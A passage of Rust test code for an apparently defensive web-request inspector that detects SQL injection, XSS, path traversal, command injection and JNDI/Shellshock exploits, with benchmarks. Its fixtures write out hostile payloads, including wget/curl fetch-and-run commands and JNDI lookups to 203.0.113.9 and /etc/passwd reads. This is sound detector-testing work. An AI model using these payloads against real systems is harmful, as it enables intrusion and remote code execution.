/// tree of the whole body and asked the allocator for every value.
#[cfg(test)]
mod same {
    use super::*;

    /// Reading a body as it was done before it was made fast.
    fn before(kind: &Body, body: &[u8]) -> InBody {
        fn look(found: &mut InBody, text: &[u8], field: &str) {
            let text = text.to_ascii_lowercase();
            if found.sql.is_none() && sql::injection(&text) {
                found.sql = Some(field.to_string());
            }
            if found.xss.is_none() && xss::script(&text) {
                found.xss = Some(field.to_string());
            }
        }
        fn json(value: &serde_json::Value, field: &str, found: &mut InBody) {
            match value {
                serde_json::Value::String(text) => look(found, text.as_bytes(), field),
                serde_json::Value::Array(items) => {
                    items.iter().for_each(|item| json(item, field, found))
                }
                serde_json::Value::Object(fields) => {
                    for (name, value) in fields {
                        look(found, name.as_bytes(), "(name)");
                        json(value, name, found);
                    }
                }
                _ => {}
            }
        }
        let mut found = InBody::default();
        match kind {
            Body::Form => {
                for pair in body.split(|b| *b == b'&') {
                    let at = pair.iter().position(|b| *b == b'=');
                    let (name, value) = pair.split_at(at.unwrap_or(pair.len()));
                    let value = value.strip_prefix(b"=").unwrap_or(value);
                    let (once, twice) = written(value);
                    for text in std::iter::once(&once).chain(&twice) {
                        look(&mut found, text, &String::from_utf8_lossy(name));
                    }
                    let (once, twice) = written(name);
                    for text in std::iter::once(&once).chain(&twice) {
                        look(&mut found, text, "(name)");
                    }
                }
            }
            Body::Json => match serde_json::from_slice::<serde_json::Value>(body) {
                Ok(value) => json(&value, "(body)", &mut found),
                Err(_) => look(&mut found, body, "(body)"),
            },
            Body::Multipart(_) => unreachable!(),
        }
        found
    }

    /// Numbers that look random and are the same every time.
    struct Dice(u64);

    impl Dice {
        fn roll(&mut self, sides: u64) -> u64 {
            self.0 ^= self.0 << 13;
            self.0 ^= self.0 >> 7;
            self.0 ^= self.0 << 17;
            self.0 % sides
        }
    }

    /// A value put together from pieces of attacks and of ordinary text.
    fn value(dice: &mut Dice) -> String {
        const PIECES: [&str; 49] = [
            "' or 1=1--",
            "1 union select 1,2",
            "<script>alert(1)</script>",
            "\" onmouseover=\"alert(1)",
            "javascript:alert(1)",
            "select",
            "from",
            "union",
            "or",
            "and",
            "it's",
            "O'Reilly",
            "--",
            "/*",
            "*/",
            ";",
            "(",
            ")",
            "=",
            "<b>",
            "</title>",
            "${alert(1)}",
            "\\",
            "\"",
            "'",
            "\n",
            "\t",
            "é",
            "sleep(5)",
            "information_schema",
            "waitfor delay",
            "1",
            "42",
            "abc",
            "Name",
            " ",
            "  ",
            "A-1_b.c~",
            "%27",
            "%3C",
            "%00",
            "+",
            "&",
            "#",
            "<svg onload=alert(1)>",
            "order by 3",
            "users",
            "a few words of text",
            "x",
        ];
        (0..dice.roll(6))
            .map(|_| PIECES[dice.roll(49) as usize])
            .collect()
    }

    /// A JSON value of some depth. No object has the same key twice.
    fn tree(dice: &mut Dice, depth: u32) -> serde_json::Value {
        match dice.roll(if depth < 4 { 8 } else { 4 }) {
            0 => serde_json::json!(dice.roll(1000)),
            1 => serde_json::json!(dice.roll(2) == 0),
            2 | 3 => serde_json::json!(value(dice)),
            4 | 5 => (0..dice.roll(5)).map(|_| tree(dice, depth + 1)).collect(),
            _ => {
                let mut fields = serde_json::Map::new();
                for n in 0..dice.roll(5) {
                    let key = match dice.roll(3) {
                        0 => value(dice) + &n.to_string(),
                        _ => format!("field{n}"),
                    };
                    fields.insert(key, tree(dice, depth + 1));
                }
                fields.into()
            }
        }
    }

    fn found(body: &InBody) -> (bool, bool) {
        (body.sql.is_some(), body.xss.is_some())
    }

    #[test]
    fn json_is_read_as_before() {
        let mut dice = Dice(0x9e37_79b9_7f4a_7c15);
        let (mut hits, mut clean) = (0, 0);
        for _ in 0..20_000 {
            let body = serde_json::to_vec(&tree(&mut dice, 0)).unwrap();
            let (now, then) = (inspect_body(&Body::Json, &body), before(&Body::Json, &body));
            let text = String::from_utf8_lossy(&body);
            assert_eq!(found(&now), found(&then), "{text}");
            match found(&now) {
                (false, false) => clean += 1,
                _ => hits += 1,
            }
            // Cut short it is no JSON any more. What was found in the text
            // as it is, is still found; what was read before the cut may
            // be found besides.
            let cut = &body[..dice.roll(body.len() as u64 + 1) as usize];
            let (now, then) = (inspect_body(&Body::Json, cut), before(&Body::Json, cut));
            let text = String::from_utf8_lossy(cut);
            assert!(now.sql.is_some() || then.sql.is_none(), "{text}");
            assert!(now.xss.is_some() || then.xss.is_none(), "{text}");
        }
        assert!(
            hits > 2000 && clean > 2000,
            "{hits} with something found, {clean} without"
        );
    }

    #[test]
    fn forms_are_read_as_before() {
        let mut dice = Dice(0x2545_f491_4f6c_dd1d);
        let (mut hits, mut clean) = (0, 0);
        for _ in 0..20_000 {
            let mut body = Vec::new();
            for n in 0..dice.roll(6) {
                // As a browser would send it, and now and then not encoded,
                // or encoded twice.
                let (name, text) = (format!("f{n}{}", value(&mut dice)), value(&mut dice));
                for (i, part) in [name, text].into_iter().enumerate() {
                    let encoded: String = part
                        .bytes()
                        .map(|b| match (b, dice.roll(12)) {
                            (b' ', 1..) => "+".to_string(),
                            (b, 1..) if b.is_ascii_alphanumeric() => (b as char).to_string(),
                            (b, 0) if b != b'&' && b != b'=' && b < 0x80 => (b as char).to_string(),
                            (b, 1) => format!("%25{b:02X}"),
                            (b, _) => format!("%{b:02x}"),
                        })
                        .collect();
                    body.extend_from_slice(encoded.as_bytes());
                    body.push(if i == 0 { b'=' } else { b'&' });
                }
            }
            let (now, then) = (inspect_body(&Body::Form, &body), before(&Body::Form, &body));
            assert_eq!(now, then, "{}", String::from_utf8_lossy(&body));
            match found(&now) {
                (false, false) => clean += 1,
                _ => hits += 1,
            }
        }
        assert!(
            hits > 2000 && clean > 2000,
            "{hits} with something found, {clean} without"
        );
    }

    #[test]
    fn says_which_field_and_reads_every_one() {
        let read = |body: &str| inspect_body(&Body::Json, body.as_bytes());
        // The key a value is under, also through a list and from deep in.
        let found = read(
            r#"{"a":{"b":["x",{"c":"1 union select 1,2"}],"d":"fine"},"e":["<script>alert(1)</script>"]}"#,
        );
        assert_eq!(
            (found.sql.as_deref(), found.xss.as_deref()),
            (Some("c"), Some("e"))
        );
        // After an object in a list, the list's other items are still under
        // the list's key.
        let found = read(r#"{"list":[{"inner":"x"},"' or 1=1--"]}"#);
        assert_eq!(found.sql.as_deref(), Some("list"));
        assert_eq!(
            read(r#"{"<script>alert(1)</script>":1}"#).xss.as_deref(),
            Some("(name)")
        );
        assert_eq!(read(r#""' or 1=1--""#).sql.as_deref(), Some("(body)"));
        // A key given twice: an application may take either, so both are
        // read. A tree keeps only the last.
        let twice = r#"{"q":"' or 1=1--","q":"fine"}"#;
        assert_eq!(read(twice).sql.as_deref(), Some("q"));
        assert_eq!(before(&Body::Json, twice.as_bytes()).sql, None);
        // Escapes are undone before a value is looked at.
        assert_eq!(
            read(r#"{"q":"<script>alert(1)</script>"}"#).xss.as_deref(),
            Some("q")
        );
        // Nested deeper than anything honest: read as text, as before, and
        // said not to be read as the application may.
        let deep = format!("{}\"' or 1=1--\"{}", "[".repeat(200), "]".repeat(200));
        let (now, then) = (read(&deep), before(&Body::Json, deep.as_bytes()));
        assert_eq!((now.sql, now.xss, now.unread), (then.sql, then.xss, true));
    }
}

/// How long reading bodies takes, for work on its speed:
/// `cargo test --release --lib body_speed -- --ignored --nocapture`
#[cfg(test)]
mod speed {
    use super::*;
    use std::time::Instant;

    /// The 16 KB of JSON and the 1 KB form of the load test, and a few
    /// other shapes of body.
    pub fn bodies() -> Vec<(&'static str, Body, Vec<u8>)> {
        let mut json = String::from("{\"items\":[");
        for i in 1..=130 {
            json.push_str(&format!("{{\"id\":{i},\"title\":\"A select few notes, or all of them\",\"note\":\"He said: use 1 or 2 spoons -- not more; then <b>stir</b>.\"}},"));
        }
        json.push_str("{\"id\":0}]}");
        let mut form = String::new();
        for i in 1..=16 {
            form.push_str(&format!(
                "field{i}=the+quick+brown+fox+jumps+over+the+lazy+dog+{i}+times&"
            ));
        }
        form.push_str("name=O%27Reilly");
        let mut ids = String::from("{\"rows\":[");
        for i in 0..700 {
            ids.push_str(&format!(
                "{{\"id\":{i},\"sku\":\"AB-{i:05}\",\"ok\":true}},"
            ));
        }
        ids.push_str("{}]}");
        let prose = format!(
            "{{\"text\":\"{}\"}}",
            "It's the user's note; she wrote: \\\"don't select all, or else\\\" (twice). "
                .repeat(220)
        );
        let escaped = format!(
            "{{\"html\":\"{}\"}}",
            "\\u003cp\\u003eLine one\\nLine two \\u0026 more\\u003c/p\\u003e ".repeat(250)
        );
        // What people write: reviews, with their apostrophes and commas.
        let said = [
            "I've had this for about three months now and it's held up really well. The battery lasts all day, which is more than I can say for the last one I owned.",
            "Arrived two days late and the box was dented, but the item itself wasn't damaged. Customer service was friendly and offered a partial refund.",
            "Does what it says. Setup took maybe ten minutes; the instructions could be clearer, though. Would I buy it again? Probably, at this price.",
            "Not great, not terrible. The colour isn't quite what the photos show (more grey than blue) and the strap feels a little cheap.",
            "My daughter loves it! She's been using it every day since her birthday. We ordered a second one for her cousin.",
            "Stopped working after six weeks. I contacted support at help@example.com and they sent a replacement, see https://example.com/returns for how.",
        ];
        let mut reviews = String::from("{\"reviews\":[");
        for i in 0..100 {
            reviews.push_str(&format!(
                "{{\"id\":{i},\"author\":\"user{i}\",\"rating\":{},\"date\":\"2026-11-{:02}T10:{:02}:00Z\",\"text\":\"{}\"}},",
                i % 5 + 1,
                i % 28 + 1,
                i % 60,
                said[i % 6]
            ));
        }
        reviews.push_str("{}]}");
        // What costs the most to look at, by the stress test of
        // 2026-12-14: as many fields as fit, each escaped twice.
        let fields = "a=%2500&".repeat(BODY_LIMIT / 8);
        let words = "the quick brown fox jumps over the lazy dog ".repeat(BODY_LIMIT / 44);
        let pairs = "a=b&".repeat(BODY_LIMIT / 4);
        vec![
            (
                "22 KB JSON, 100 reviews in prose",
                Body::Json,
                reviews.into_bytes(),
            ),
            (
                "16 KB JSON, 130 objects of text",
                Body::Json,
                json.into_bytes(),
            ),
            ("1 KB form", Body::Form, form.into_bytes()),
            ("16 KB JSON, 700 rows of ids", Body::Json, ids.into_bytes()),
            (
                "16 KB JSON, one long text with quotes",
                Body::Json,
                prose.into_bytes(),
            ),
            (
                "16 KB JSON, one long escaped text",
                Body::Json,
                escaped.into_bytes(),
            ),
            (
                "64 KB form, 8,192 fields escaped twice",
                Body::Form,
                fields.into_bytes(),
            ),
            (
                "64 KB form, 16,384 plain fields",
                Body::Form,
                pairs.into_bytes(),
            ),
            (
                "64 KB form, one field of words",
                Body::Form,
                format!("a={words}").into_bytes(),
            ),
        ]
    }

    fn micros(times: u32, mut work: impl FnMut()) -> f64 {
        let start = Instant::now();
        for _ in 0..times {
            work();
        }
        start.elapsed().as_secs_f64() * 1e6 / f64::from(times)
    }

    /// One body over and over for ten seconds, for a profiler to look at:
    /// `BODY=0 cargo test --release --lib body_spin -- --ignored`
    #[test]
    #[ignore = "a measurement, not a test"]
    fn body_spin() {
        let which: usize = std::env::var("BODY")
            .ok()
            .and_then(|n| n.parse().ok())
            .unwrap_or(0);
        let (name, kind, body) = bodies().swap_remove(which);
        let start = Instant::now();
        let mut times = 0u64;
        while start.elapsed().as_secs() < 10 {
            std::hint::black_box(inspect_body(&kind, std::hint::black_box(&body)));
            times += 1;
        }
        eprintln!(
            "{name}: {:.1} us",
            start.elapsed().as_secs_f64() * 1e6 / times as f64
        );
    }

    #[test]
    #[ignore = "a measurement, not a test"]
    fn body_speed() {
        for (name, kind, body) in bodies() {
            let whole = micros(2000, || {
                std::hint::black_box(inspect_body(&kind, std::hint::black_box(&body)));
            });
            let parse = match kind {
                Body::Json => micros(2000, || {
                    let _ =
                        std::hint::black_box(serde_json::from_slice::<serde_json::Value>(&body));
                }),
                _ => 0.0,
            };
            // The two detectors alone, on every string of the body.
            let mut strings = Vec::new();
            fn collect(value: &serde_json::Value, into: &mut Vec<Vec<u8>>) {
                match value {
                    serde_json::Value::String(text) => {
                        into.push(text.to_ascii_lowercase().into_bytes())
                    }
                    serde_json::Value::Array(items) => {
                        items.iter().for_each(|item| collect(item, into))
                    }
                    serde_json::Value::Object(fields) => fields.iter().for_each(|(key, value)| {
                        into.push(key.to_ascii_lowercase().into_bytes());
                        collect(value, into);
                    }),
                    _ => {}
                }
            }
            if let Ok(tree) = serde_json::from_slice::<serde_json::Value>(&body) {
                collect(&tree, &mut strings);
            }
            let mut scratch = sql::Scratch::default();
            let sql = micros(2000, || {
                for text in &strings {
                    std::hint::black_box(sql::injection_with(text, &mut scratch));
                }
            });
            let xss = micros(2000, || {
                for text in &strings {
                    std::hint::black_box(xss::script(text));
                }
            });
            eprintln!(
                "{name:38} {:6} bytes  inspect {whole:6.1} us  (tree alone {parse:5.1}; on its {} strings: sql {sql:5.1}, xss {xss:5.1})",
                body.len(),
                strings.len()
            );
        }
    }

    #[test]
    fn scanner_targets_are_told_however_they_are_spelled() {
        for path in [
            "/wp-login.php",
            "/wp-login.ph%70",
            "/backup%2esql",
            "/%2eenv",
            "/./wp-login.php",
        ] {
            assert!(scanner_target(path).is_some(), "{path}");
        }
        assert!(scanner_target("/missing/page").is_none());
        assert!(scanner_target("/missing%20page").is_none());
    }

    /// What is found in headers, as `headers` reads them: the places of
    /// SQL and of script, the first of each.
    fn in_headers(given: &[(&str, &str)]) -> (Option<String>, Option<String>) {
        let mut map = http::HeaderMap::new();
        for (name, value) in given {
            let name = http::HeaderName::from_bytes(name.as_bytes()).unwrap();
            map.append(
                name,
                http::HeaderValue::from_bytes(value.as_bytes()).unwrap(),
            );
        }
        let found = headers(&map);
        let first = |finding| {
            let mut all = found.iter().filter(|value| value.finding == finding);
            all.next().map(|value| value.place.to_string())
        };
        (first(Finding::SqlInjection), first(Finding::Xss))
    }

    /// Every finding in a path and query.
    fn found(uri: &str) -> Vec<&'static str> {
        let uri: http::Uri = uri.parse().unwrap();
        let found = inspect(&uri);
        (Finding::ALL.into_iter())
            .filter(|finding| found.has(*finding))
            .map(Finding::name)
            .collect()
    }

    /// Every finding in the headers, with the place it was in.
    fn all_in_headers(given: &[(&str, &str)]) -> Vec<(&'static str, &'static str)> {
        let mut map = http::HeaderMap::new();
        for (name, value) in given {
            let name = http::HeaderName::from_bytes(name.as_bytes()).unwrap();
            map.append(
                name,
                http::HeaderValue::from_bytes(value.as_bytes()).unwrap(),
            );
        }
        (headers(&map).iter())
            .map(|value| (value.finding.name(), value.place))
            .collect()
    }

    #[test]
    fn files_commands_and_exploits_are_found_in_a_query() {
        for (uri, findings) in [
            ("/view?file=../../../etc/passwd", &["file_inclusion"][..]),
            (
                "/view?file=..%2F..%2F..%2Fetc%2Fpasswd",
                &["file_inclusion"],
            ),
            (
                "/view?file=..%252F..%252F..%252Fetc%252Fpasswd",
                &["file_inclusion"],
            ),
            ("/view?file=%2Fetc%2Fpasswd", &["file_inclusion"]),
            ("/view?file=....//....//etc/passwd", &["file_inclusion"]),
            ("/view?file=c:%5Cboot.ini", &["file_inclusion"]),
            (
                "/view?page=php://filter/convert.base64-encode/resource=index",
                &["file_inclusion"],
            ),
            ("/view?../../../etc/passwd=1", &["file_inclusion"]),
            (
                "/ping?host=127.0.0.1;cat+/etc/passwd",
                &["command_injection"],
            ),
            ("/ping?host=%7Cid", &["command_injection"]),
            ("/ping?host=127.0.0.1%7Cwhoami", &["command_injection"]),
            ("/ping?host=$(id)", &["command_injection"]),
            ("/ping?host=%60id%60", &["command_injection"]),
            (
                "/ping?host=x%26%26wget+http://203.0.113.9/x",
                &["command_injection"],
            ),
            ("/run?%3Bid=1", &["command_injection"]),
            ("/x?q=$%7Bjndi:ldap://203.0.113.9/a%7D", &["exploit"]),
            (
                "/x?q=$%7B$%7Blower:j%7Dndi:ldap://203.0.113.9/a%7D",
                &["exploit"],
            ),
            ("/x?q=()+%7B+:;+%7D;+echo+x", &["exploit"]),
            ("/x?$%7Bjndi:dns://x.test%7D=1", &["exploit"]),
            // In the path, where a lookup is logged as it is anywhere.
            ("/a/$%7Bjndi:dns:%2F%2Fx.test%7D", &["exploit"]),
            ("/$%7Bjndi:ldap:%2F%2F203.0.113.9%2Fa%7D/b", &["exploit"]),
            // A lookup that is in no one parameter and no one name.
            (
                "/x?q=$%7B$%7Bx&:-j%7Dndi:ldap://203.0.113.9/a%7D",
                &["exploit"],
            ),
            (
                "/a/$%7B$%7Bx?:-j%7Dndi:ldap://203.0.113.9/a%7D",
                &["exploit"],
            ),
            (
                "/a/$%7B$%7Bx/:-j%7Dndi:ldap:/203.0.113.9/a%7D",
                &["exploit"],
            ),
            (
                "/a/%24%7B%24%7Bx?:-j%7Dndi:ldap://203.0.113.9/a%7D",
                &["exploit"],
            ),
            (
                "/a/%2524%257B%2524%257Bx?:-j%257Dndi:ldap://203.0.113.9/a%257D",
                &["odd_encoding", "exploit"],
            ),
        ] {
            assert_eq!(found(uri), findings, "{uri}");
        }
        let uri: http::Uri = "/view?a=1&file=../../../etc/passwd".parse().unwrap();
        assert_eq!(inspect(&uri).param(Finding::FileInclusion), Some("file"));
        let uri: http::Uri = "/x/$%7Bjndi:dns:%2F%2Fx.test%7D".parse().unwrap();
        assert_eq!(inspect(&uri).param(Finding::Exploit), Some("(path)"));
    }

    #[test]
    fn honest_values_are_neither_files_nor_commands() {
        for uri in [
            "/docs?next=../index.html",
            "/docs?next=../../guide/start.html",
            "/files?path=/home/ada/notes.txt",
            "/files?dir=/var/www/html/uploads",
            "/edit?file=src/main.rs&line=3",
            "/redirect?to=/etc",
            "/search?q=etc+passwd",
            "/search?q=cat+%7C+grep",
            "/search?q=how+to+use+curl",
            "/search?q=ls+-la",
            "/api?cmd=ls",
            "/api?fields=id;name;price",
            "/api?filter=a%7Cb%7Cc",
            "/t?utm=hp%7Cgen%7Ctop%7Cwomen",
            "/t?v=$%7Bprice%7D",
            "/t?v=$(this)",
            "/t?tpl=%7B%7Buser.name%7D%7D",
            "/t?f=(a)+%7Bb%7D",
            "/a;b/c;id",
            "/a/b%7Cid",
        ] {
            assert_eq!(found(uri), [] as [&str; 0], "{uri}");
        }
    }

    #[test]
    fn files_commands_and_exploits_are_found_in_headers() {
        for (name, value, findings) in [
            (
                "cookie",
                "lang=../../../etc/passwd",
                &[("file_inclusion", "(cookie)")][..],
            ),
            // All of it what a token is made of.
            (
                "cookie",
                "tpl=/etc/passwd",
                &[("file_inclusion", "(cookie)")],
            ),
            (
                "cookie",
                "lang=..%2F..%2F..%2Fetc%2Fpasswd",
                &[("file_inclusion", "(cookie)")],
            ),
            ("cookie", "id=1;cat /etc/passwd", &[]),
            // A quoted value is read to the quote that closes it too.
            (
                "cookie",
                "a=\"x; wget http://203.0.113.9/x -O /tmp/x; sh /tmp/x\"",
                &[("command_injection", "(cookie)")],
            ),
            (
                "cookie",
                "s=1; a = \"x\\\"; curl http://203.0.113.9/x | sh\"; b=2",
                &[("command_injection", "(cookie)")],
            ),
            // One that is never closed is cut at each `;`, as before.
            ("cookie", "a=\"x; wget; b=2", &[]),
            ("cookie", "theme=\"dark; compact\"; lang=\"en; q=1\"", &[]),
            (
                "cookie",
                "id=x|/usr/bin/id",
                &[("command_injection", "(cookie)")],
            ),
            (
                "cookie",
                "id=$(sleep 5)",
                &[("command_injection", "(cookie)")],
            ),
            (
                "cookie",
                "a=${jndi:ldap://203.0.113.9/a}",
                &[("exploit", "(cookie)")],
            ),
            (
                "user-agent",
                "() { :; }; /bin/bash -c 'id'",
                &[
                    ("command_injection", "(user-agent)"),
                    ("exploit", "(user-agent)"),
                ],
            ),
            (
                "user-agent",
                "${jndi:ldap://203.0.113.9/a}",
                &[("exploit", "(user-agent)")],
            ),
            (
                "user-agent",
                "x; wget http://203.0.113.9/x",
                &[("command_injection", "(user-agent)")],
            ),
            (
                "referer",
                "https://x.test/?a=${jndi:ldap://203.0.113.9/a}",
                &[("exploit", "(referer)")],
            ),
            (
                "referer",
                "https://x.test/?a=;wget http://203.0.113.9/x",
                &[("command_injection", "(referer)")],
            ),
            // A `Referer` is an address, with a path of its own.
            ("referer", "https://x.test/a/../../../etc/passwd", &[]),
            // Any other header, for what is known alone.
            (
                "x-api-version",
                "${jndi:ldap://203.0.113.9/a}",
                &[("exploit", "(header)")],
            ),
            (
                "x-forwarded-for",
                "${${::-j}${::-n}${::-d}${::-i}:rmi://203.0.113.9/a}",
                &[("exploit", "(header)")],
            ),
            (
                "authorization",
                "Bearer ${JNDI:LDAP://203.0.113.9/a}",
                &[("exploit", "(header)")],
            ),
            (
                "x-test",
                "() { :;}; echo; /bin/cat /etc/passwd",
                &[("exploit", "(header)")],
            ),
            (
                "x-test",
                "../../../etc/passwd; cat /etc/passwd; ' or 1=1--",
                &[],
            ),
            // A lookup that is in no one cookie.
            (
                "cookie",
                "a=${${x;:-j}ndi:ldap://203.0.113.9/a}",
                &[("exploit", "(cookie)")],
            ),
            ("cookie", "() { :; }; echo x", &[("exploit", "(cookie)")]),
            ("cookie", "() { :;};echo", &[("exploit", "(cookie)")]),
        ] {
            assert_eq!(
                all_in_headers(&[(name, value)]),
                findings,
                "{name}: {value}"
            );
        }
    }

    #[test]
    fn honest_headers_are_neither_files_nor_commands() {
        for (name, value) in [
            ("cookie", "path=/docs/../index.html"),
            ("cookie", "token=/9j/4AAQSkZJRgABAQAAAQABAAD/2w=="),
            ("cookie", "next=/etc"),
            ("cookie", "a=b..c; d=e/../f"),
            ("cookie", "utm=hp|gen|top|women; s=a;id=7"),
            ("cookie", "cart={\"items\":[1,2],\"note\":\"$5 (each)\"}"),
            (
                "user-agent",
                "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
            ),
            (
                "user-agent",
                "Mozilla/5.0 (Linux; U; Android 14; en-us; wv) AppleWebKit/537.36 (KHTML, like Gecko)",
            ),
            ("user-agent", "curl/8.11.1"),
            ("user-agent", "Wget/1.24.5"),
            ("user-agent", "python-requests/2.32.3"),
            ("user-agent", "git/2.47.1"),
            (
                "user-agent",
                "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
            ),
            ("referer", "https://x.test/search?q=cat+%7C+grep&page=2"),
            ("referer", "https://x.test/a/../b"),
            ("accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"),
            ("x-price", "$5 (each)"),
            ("x-template", "${name} (x)"),
            ("if-none-match", "W/\"(a)\""),
            (
                "sec-ch-ua",
                "\"Chromium\";v=\"140\", \"Not)A;Brand\";v=\"24\"",
            ),
        ] {
            assert_eq!(all_in_headers(&[(name, value)]), [], "{name}: {value}");
        }
    }

    #[test]
    fn files_commands_and_exploits_are_found_in_a_body() {
        let seen = |kind: &Body, body: &str| {
            let found = inspect_body(kind, body.as_bytes());
            (
                found.sql,
                found.xss,
                found.file,
                found.command,
                found.exploit,
            )
        };
        let field = |name: &str| Some(name.to_string());
        assert_eq!(
            seen(&Body::Form, "a=1&file=..%2F..%2F..%2Fetc%2Fpasswd"),
            (None, None, field("file"), None, None)
        );
        assert_eq!(
            seen(&Body::Form, "host=127.0.0.1%3B+cat+%2Fetc%2Fpasswd"),
            (None, None, None, field("host"), None)
        );
        assert_eq!(
            seen(
                &Body::Form,
                "q=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%2Fa%7D"
            ),
            (None, None, None, None, field("q"))
        );
        assert_eq!(
            seen(
                &Body::Json,
                r#"{"a":{"file":"php://input"},"host":"x | /bin/cat /etc/passwd"}"#
            ),
            (None, None, field("file"), field("host"), None)
        );
        assert_eq!(
            seen(&Body::Json, r#"{"user":"${jndi:ldap://203.0.113.9/a}"}"#),
            (None, None, None, None, field("user"))
        );
        assert!(
            seen(&Body::Json, r#"{"${JNDI:LDAP://203.0.113.9/a}":1}"#)
                .4
                .is_some()
        );
        let parts = "--XyZ\r\nContent-Disposition: form-data; name=\"f\"; filename=\"../../../etc/passwd\"\r\n\r\nx\r\n--XyZ--";
        assert_eq!(
            seen(&Body::Multipart("XyZ".into()), parts),
            (None, None, field("(filename)"), None, None)
        );
        // What people write in a form is none of them.
        for honest in [
            "note=see+..%2FREADME+and+..%2F..%2Fdocs",
            "text=run+%60ls+-la%60+to+list+the+files",
            "q=cats+%7C+dogs%3B+birds",
            "price=%245+(each)",
            "tpl=%24%7Bname%7D",
        ] {
            assert_eq!(
                seen(&Body::Form, honest),
                (None, None, None, None, None),
                "{honest}"
            );
        }
    }

    #[test]
    fn honest_headers_are_left_alone() {
        // From what honest browsers and sites send, as OWASP's Core Rule
        // Set has had to learn to let through: sessions with `||` in them,
        // JSON of trackers and consent, a `User-Agent` inside a cookie.
        let cookies = [
            "_wp_session=954dee8e3c327fbb4687b9ce75d65b16||1769315641||1703463771",
            "wp_woocommerce_session_c3a2=t_74486af93b6e%7C%7C1721401717%7C%7C1739915330%7C%7Cd1851da70dc0",
            "_ga_5WLQM4K1ZX=GS2.2.s1764611073$o1$g1$t1764658893$j60$l0$h0",
            "FCCDCF=%5Bnull%2Cnull%2C%5B%5B32%2C%22%5B%5C%2217891cd2-fd1c%5C%22%2C%5B1764611074%2C138000000%5D%5D%22%5D%5D%5D",
            "pbjs-id5id_last=Tue%2C%2002%20Dec%202025%2007%3A01%3A38%20GMT",
            "xf_user=21789%2CGFQEEUuPfw7ikPONnk7eANCiIGcb8DPhP2HiABoU",
            "bcookie=\"v=2&8ee647b6-36d4-45ee-93af-0b6260155a7b\"",
            "comment_author_79304=Anna+%26+Tom; comment_author_url=https%3A%2F%2Fexample.org",
            "sbjs_udata=vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28Windows%20NT%2010.0%3B%20Win64%3B%20x64%29",
            "_abck=63BBFFD179C21B7D58F52774DFEFDFCC~-1~YAAQLAXx9v3vybX/2Gdezv109oT~-1~-1~-1",
            "UserName=O%27Reilly; messages=\"0a1b2c$[[\\\"__json_message\\\"\\0540\\05425\\054\\\"Saved.\\\"]]\"",
        ];
        for cookie in cookies {
            assert_eq!(in_headers(&[("cookie", cookie)]), (None, None), "{cookie}");
        }
        let agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "[FBAN/FB4A;FBAV/3.4;FBBV/258875;FBDM/{density=0.75,width=240,height=320};FBLC/tr_TR;FBCR/o2 - de;]",
            "kube-probe/1.31",
            "curl/8.5.0",
            "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        ];
        for agent in agents {
            assert_eq!(
                in_headers(&[("user-agent", agent)]),
                (None, None),
                "{agent}"
            );
        }
        // The page a picture is on, and a search for HTML on it: the
        // `Referer` is not looked at for script.
        for referer in [
            "https://shop.example/c/shoes?size=42,43&color=red,blue&sort=price_asc",
            "https://example.com/search?q=how+to+use+%3Cscript%3E+tag+in+html",
        ] {
            assert_eq!(
                in_headers(&[("referer", referer)]),
                (None, None),
                "{referer}"
            );
        }
    }

    #[test]
    fn attacks_in_headers_are_found() {
        let sql = || (Some(String::from("(cookie)")), None);
        assert_eq!(in_headers(&[("cookie", "id=1' or 1=1--")]), sql());
        // However it is written: quoted, padded, encoded, with `+` for
        // blanks as PHP reads a cookie, in the second of two headers.
        assert_eq!(in_headers(&[("cookie", "id=\"1' or 1=1--\"")]), sql());
        assert_eq!(
            in_headers(&[("cookie", "a=1;\t id = 1%27%20union%20select%201,2--")]),
            sql()
        );
        assert_eq!(in_headers(&[("cookie", "id=1%2527%20or%201%3D1--")]), sql());
        assert_eq!(
            in_headers(&[("cookie", "id=1+union+select+password+from+users--")]),
            sql()
        );
        assert_eq!(
            in_headers(&[("cookie", "a=1"), ("cookie", "id=' or 1=1--")]),
            sql()
        );
        assert_eq!(
            in_headers(&[("cookie", "<script>alert(1)</script>=1")]),
            (None, Some(String::from("(cookie name)")))
        );
        assert_eq!(
            in_headers(&[("cookie", "c=%3Csvg%20onload%3Dalert(7)%3E")]),
            (None, Some(String::from("(cookie)")))
        );
        assert_eq!(
            in_headers(&[("cookie", "theme=%3Csvg%20onload%3Dalert(1)%3E")]),
            (None, Some(String::from("(cookie)")))
        );
        assert_eq!(
            in_headers(&[(
                "user-agent",
                "Mozilla/5.0 <script>alert(document.cookie)</script>"
            )]),
            (None, Some(String::from("(user-agent)")))
        );
        assert_eq!(
            in_headers(&[("user-agent", "x' and sleep(5)-- ")]),
            (Some(String::from("(user-agent)")), None)
        );
        assert_eq!(
            in_headers(&[(
                "referer",
                "https://x.test/?id=1' union select null,version()--"
            )]),
            (Some(String::from("(referer)")), None)
        );
    }

    #[test]
    fn a_header_value_has_one_print_wherever_it_is_found() {
        let prints = |cookie: &str| {
            let mut map = http::HeaderMap::new();
            map.insert(http::header::COOKIE, cookie.parse().unwrap());
            headers(&map)
                .iter()
                .map(|value| value.print)
                .collect::<Vec<_>>()
        };
        let one = prints("id=1' or 1=1--");
        assert_eq!(one.len(), 1);
        assert!(of_a_header(one[0]) && one[0] != 0);
        // The same value is the same print; another is another.
        assert_eq!(prints("a=b; id=1' or 1=1--"), one);
        assert_ne!(prints("id=2' or 1=1--"), one);
        // A path's is odd, so that the two are told apart.
        assert!(!of_a_header(fingerprint("/x.php")));
        // Every value is said, not only the first.
        assert_eq!(
            prints("id=1' or 1=1--; theme=<script>alert(1)</script>").len(),
            2
        );
    }

    #[test]
    fn quoted_cookies_are_read_as_python_reads_them() {
        assert_eq!(unquoted(br#"\074script\076"#), b"<script>");
        assert_eq!(unquoted(br#"a\"b\\c\0"#), br#"a"b\c0"#);
        // Four octal digits are three and one; 8 is no octal digit.
        assert_eq!(unquoted(br#"\0471"#), b"'1");
        assert_eq!(unquoted(br#"\08"#), b"08");
        let script = r#"x="\074script\076alert(1)\074/script\076""#;
        assert_eq!(
